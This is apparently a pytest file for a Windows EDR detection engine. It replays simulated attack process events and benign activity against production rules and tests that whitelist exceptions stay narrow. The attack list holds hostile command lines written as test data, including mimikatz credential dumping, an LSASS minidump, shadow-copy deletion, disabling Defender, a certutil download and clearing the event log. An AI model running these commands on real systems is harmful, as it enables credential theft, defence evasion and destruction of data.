"""
Attack replay: feeds simulated attacks and normal activity through the real
DetectionEngine with the production config/rules.yaml.

Guards against whitelist entries that hide attacks. Attackers mostly use tools
that live in System32, so trusting a folder or a bare process name blinds the EDR.
"""
from __future__ import annotations

import os
import types
from pathlib import Path

import pytest
import yaml

from ihadrs.constants import EventType, MonitorType
from ihadrs.core.config import IHADRSConfig
from ihadrs.core.event_bus import BusEvent
from ihadrs.detection.engine import DetectionEngine
from ihadrs.models.events import ProcessEvent, make_file_event

RULES_FILE = Path(__file__).parents[2] / "config" / "rules.yaml"
SYS32 = "C:\\Windows\\System32"
POWERSHELL = SYS32 + "\\WindowsPowerShell\\v1.0\\powershell.exe"
TEMP = "C:\\Users\\a\\AppData\\Local\\Temp"


def _proc(path: str, cmd: str, parent: str = "cmd.exe", parent_pid: int = 9) -> ProcessEvent:
    return ProcessEvent(
        event_type=EventType.PROCESS_CREATED, source_monitor=MonitorType.PROCESS,
        pid=4242, process_name=path.rsplit("\\", 1)[-1], image_path=path,
        command_line=cmd, parent_name=parent, parent_pid=parent_pid,
    )


async def _engine(rules_file: Path = RULES_FILE):
    alerts: list = []
    config = IHADRSConfig.model_validate({
        "app": {"require_admin": False},
        "detection": {"rules_file": str(rules_file)},
        "api": {"enabled": False, "token": "test"},
    })
    bus = types.SimpleNamespace(publish=lambda e: alerts.append(e.payload))
    engine = DetectionEngine(config, bus)
    await engine.initialize()

    def replay(*events) -> set[str]:
        alerts.clear()
        for event in events:
            engine.process_event(BusEvent(
                event_type=event.event_type, source="replay", payload=event,
            ))
        return {rid for alert in alerts for rid in alert.evidence.triggered_rule_ids}

    return replay


def _rules_with_whitelist(tmp_path: Path, **whitelist) -> Path:
    data = yaml.safe_load(RULES_FILE.read_text(encoding="utf-8"))
    data["whitelist"].update(whitelist)
    path = tmp_path / "rules.yaml"
    path.write_text(yaml.safe_dump(data), encoding="utf-8")
    return path


_NO_RULE = pytest.mark.xfail(strict=True, reason="No matching rule yet (plan task 15)")

ATTACKS = [
    pytest.param(_proc(POWERSHELL, "powershell.exe -enc SQBFAFgA"), "R001", id="encoded-powershell"),
    pytest.param(_proc(SYS32 + "\\cmd.exe", "cmd.exe /c whoami", "winword.exe"), "R002", id="word-spawns-cmd"),
    pytest.param(_proc(POWERSHELL, "powershell.exe -w hidden iwr http://x/y", "winword.exe"), "R002", id="word-spawns-powershell"),
    pytest.param(_proc(SYS32 + "\\vssadmin.exe", "vssadmin delete shadows /all /quiet"), "R004", id="shadow-copy-deletion"),
    pytest.param(_proc(POWERSHELL, "powershell Set-MpPreference -DisableRealtimeMonitoring $true"), "R018", id="defender-disabled"),
    pytest.param(_proc(SYS32 + "\\schtasks.exe", "schtasks /create /tn u /tr c:\\x.exe /sc onlogon"), "R013", id="scheduled-task"),
    pytest.param(_proc(SYS32 + "\\rundll32.exe", "rundll32 comsvcs.dll, MiniDump 600 lsass.dmp full"), "R005", id="lsass-dump"),
    pytest.param(_proc(TEMP + "\\mimikatz.exe", "mimikatz sekurlsa::logonpasswords"), "R005", id="mimikatz"),
    pytest.param(_proc(TEMP + "\\chrome.exe", "chrome.exe sekurlsa::logonpasswords"), "R005", id="mimikatz-renamed-chrome"),
    pytest.param(make_file_event(file_path=SYS32 + "\\drivers\\etc\\hosts", change_type="modified"), "R023", id="hosts-file"),
    pytest.param(_proc(SYS32 + "\\certutil.exe", "certutil -urlcache -split -f http://x/a.exe a.exe"), "R006", id="certutil-download", marks=_NO_RULE),
    pytest.param(_proc(SYS32 + "\\wevtutil.exe", "wevtutil cl Security"), "", id="event-log-cleared", marks=_NO_RULE),
]


@pytest.mark.asyncio
@pytest.mark.parametrize("event, rule_id", ATTACKS)
async def test_attack_is_detected(event, rule_id):
    replay = await _engine()
    fired = replay(event)
    assert fired
    assert not rule_id or rule_id in fired


@pytest.mark.asyncio
@pytest.mark.parametrize("path", [
    "C:\\Program Files\\Vendor\\tool.exe",
    "C:\\Windows\\SysWOW64\\tool.exe",
    "C:\\Users\\a\\AppData\\Local\\Microsoft\\tool.exe",
    TEMP + "\\svchost.exe",
    TEMP + "\\python.exe",
])
async def test_no_location_or_name_is_trusted(path):
    replay = await _engine()
    assert "R005" in replay(_proc(path, "x sekurlsa::logonpasswords"))


@pytest.mark.asyncio
async def test_normal_activity_is_quiet():
    replay = await _engine()
    assert replay(
        _proc(SYS32 + "\\svchost.exe", "svchost.exe -k netsvcs -p", "services.exe"),
        _proc(SYS32 + "\\dllhost.exe", "DllHost.exe /Processid:{AB8902B4}", "svchost.exe"),
        _proc(POWERSHELL, "powershell.exe", "explorer.exe"),
        _proc("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe --type=renderer", "chrome.exe"),
        make_file_event(file_path=SYS32 + "\\config\\SOFTWARE.LOG1", change_type="modified"),
    ) == set()


@pytest.mark.asyncio
async def test_only_the_edrs_own_child_processes_are_skipped():
    """AuthMonitor starts PowerShell every few seconds; another python.exe must not get a pass."""
    burst = lambda ppid: [_proc(POWERSHELL, "powershell -Command x", "python.exe", ppid)] * 6

    assert (await _engine())(*burst(os.getpid())) == set()
    assert "RAPID_SHELL_SPAWN" in (await _engine())(*burst(os.getpid() + 1))


@pytest.mark.asyncio
async def test_exception_silences_only_its_rule_and_path(tmp_path):
    rules = _rules_with_whitelist(tmp_path, exceptions=[
        {"rule": "R017", "path": "C:\\Users\\*\\AppData\\Local\\Temp\\updater.exe"},
    ])
    replay = await _engine(rules)

    assert replay(_proc(TEMP + "\\updater.exe", "updater.exe inject")) == set()
    assert "R017" in replay(_proc(TEMP + "\\other.exe", "other.exe inject"))
    assert "R017" in replay(_proc(TEMP + "\\sub\\updater.exe", "updater.exe inject"))
    assert "R005" in replay(_proc(TEMP + "\\updater.exe", "updater sekurlsa::logonpasswords"))


@pytest.mark.asyncio
@pytest.mark.parametrize("bad", [
    {"rule": "R017"},
    {"path": TEMP + "\\*"},
    {"rule": "R017", "path": "updater.exe"},
    {"rule": "R017", "path": "*"},
    "R017",
])
async def test_incomplete_exception_is_ignored(tmp_path, bad):
    replay = await _engine(_rules_with_whitelist(tmp_path, exceptions=[bad]))
    assert "R017" in replay(_proc(TEMP + "\\updater.exe", "updater.exe inject"))


@pytest.mark.asyncio
async def test_old_trust_lists_no_longer_hide_attacks(tmp_path):
    rules = _rules_with_whitelist(
        tmp_path, trusted_processes=["powershell.exe"], trusted_paths=["C:\\Windows\\System32\\*"],
    )
    assert "R001" in (await _engine(rules))(_proc(POWERSHELL, "powershell.exe -enc SQBFAFgA"))
